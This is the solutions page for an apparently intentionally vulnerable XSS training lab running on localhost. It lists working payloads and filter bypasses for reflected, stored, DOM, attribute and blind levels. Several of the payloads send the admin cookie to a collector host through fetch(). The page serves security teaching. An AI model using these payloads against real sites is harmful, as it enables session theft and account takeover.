# XSS Training Lab — Solutions

> **INTENTIONALLY VULNERABLE: DO NOT DEPLOY**
>
> These proofs are for the isolated lab at `http://localhost:8080` and its collector at `http://localhost:9000` only. The flags and admin cookie are fake.

Set the level in the top bar before each challenge. For Reflected, DOM, and Attribute, use the `alert(1)` practice detector. For Stored and Blind, the bot visits the page and the payload sends the current fake `admin_flag` cookie to the collector. Submit the displayed flag at `/progress`.

| Module | Level | Input / payload | Why it works |
| --- | --- | --- | --- |
| Reflected | Low | Search for `<img src=x onerror=alert(1)>` | The search term is echoed as raw HTML. |
| Reflected | Medium | Search for `<ScRiPt>alert(1)</ScRiPt>` | The case-sensitive script filter misses the mixed-case tag, which the HTML parser recognizes. |
| Reflected | High | Search for `\';alert(1)//` | The result body is encoded, but the separate JavaScript string fails to escape the input backslash. |
| Stored | Low | Comment: `<script>fetch('http://localhost:9000/c?cookie='+encodeURIComponent(document.cookie))</script>` | The comment is stored and rendered raw in the guestbook the bot visits. |
| Stored | Medium | Comment: `<svg onload="fetch('http://localhost:9000/c?cookie='+encodeURIComponent(document.cookie))"></svg>` | The medium filter removes script elements, but leaves the SVG load handler. |
| Stored | High | Comment: `<img src=x ONERROR="fetch('http://localhost:9000/c?cookie='+encodeURIComponent(document.cookie))">` | The tag allowlist retains `img`, and the case-sensitive event filter misses uppercase `ONERROR`. |
| DOM-based | Low | Open `/dom?level=low#%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E` | The fragment is decoded into the widget's `innerHTML`. |
| DOM-based | Medium | Open `/dom?level=medium&next=javascript%3Aalert(1)`, then click **Back** | The Back link accepts a JavaScript URL because the filter only checks for `<`. |
| DOM-based | High | Report `http://localhost:9000/attacker/` to the bot, or open it and use **Send message** | The attacker page sends HTML by `postMessage`; the high-level listener trusts the sender and writes to `innerHTML`. |
| Attribute | Low | Set display name to `"><img src=x onerror=alert(1)>` | The name breaks out of its raw input attribute and is also rendered raw on the profile card. |
| Attribute | Medium | Set display name to `" autofocus onfocus="alert(1)" x="` | Angle brackets are encoded, but the unencoded quote creates an autofocus event attribute. |
| Attribute | High | Set Website to `JaVaScRiPt:alert(1)` and click **Visit website** | The scheme check only blocks lowercase `javascript:`; URL schemes are case-insensitive. |
| Blind | Low | Ticket message: `<img src=x onerror="fetch('http://localhost:9000/c?cookie='+encodeURIComponent(document.cookie))">` | The admin ticket detail renders the message as raw HTML. |
| Blind | Medium | Ticket name: `<img src=x onerror="fetch('http://localhost:9000/c?cookie='+encodeURIComponent(document.cookie))">` | The message is encoded, but the name field remains raw in the admin view. |
| Blind | High | Ticket email: `<script src="/api/jsonp?callback=fetch('http://localhost:9000/c?cookie='%2BencodeURIComponent(document.cookie))%2F%2F"></script>` | The email is raw on the detail page; a reflected JSONP callback runs as a same-origin script permitted by the vulnerable CSP. |

In Secure mode, HTML content is encoded, DOM output uses `textContent`, message origin is checked, URL schemes are restricted, admin fields are escaped, the admin cookie becomes `HttpOnly`/`SameSite=Strict`, and JSONP is disabled.

The callback dashboard records request headers and query data for learning purposes. Reset the database and collector with the **Reset lab data** button, or remove the volume with `docker compose down -v`.

If you changed `COLLECTOR_PORT` in `.env`, replace `9000` in callback URLs with that port.
